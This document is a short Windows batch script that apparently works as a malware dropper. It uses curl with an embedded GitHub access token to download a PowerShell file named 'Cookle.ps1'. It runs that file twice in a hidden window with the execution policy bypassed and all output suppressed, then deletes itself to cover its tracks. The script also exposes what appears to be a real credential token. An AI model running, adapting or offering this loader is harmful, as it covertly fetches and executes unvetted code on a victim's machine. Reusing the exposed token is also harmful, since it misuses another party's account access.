curl --silent --show-error --fail \
     -H "Authorization: token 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" \
     -H "Accept: application/vnd.github.v3.raw" \
     -L "https://github.com" \
     -o Cookle.ps1 >nul 2>&1 && start "" /B powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File "Cookle.ps1"  >nul 2>&1 && start "" /B powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File "Cookle.ps1"
start /b "" cmd /c "timeout /t 1 /nobreak >nul & del /f /q "%~f0"" & exit
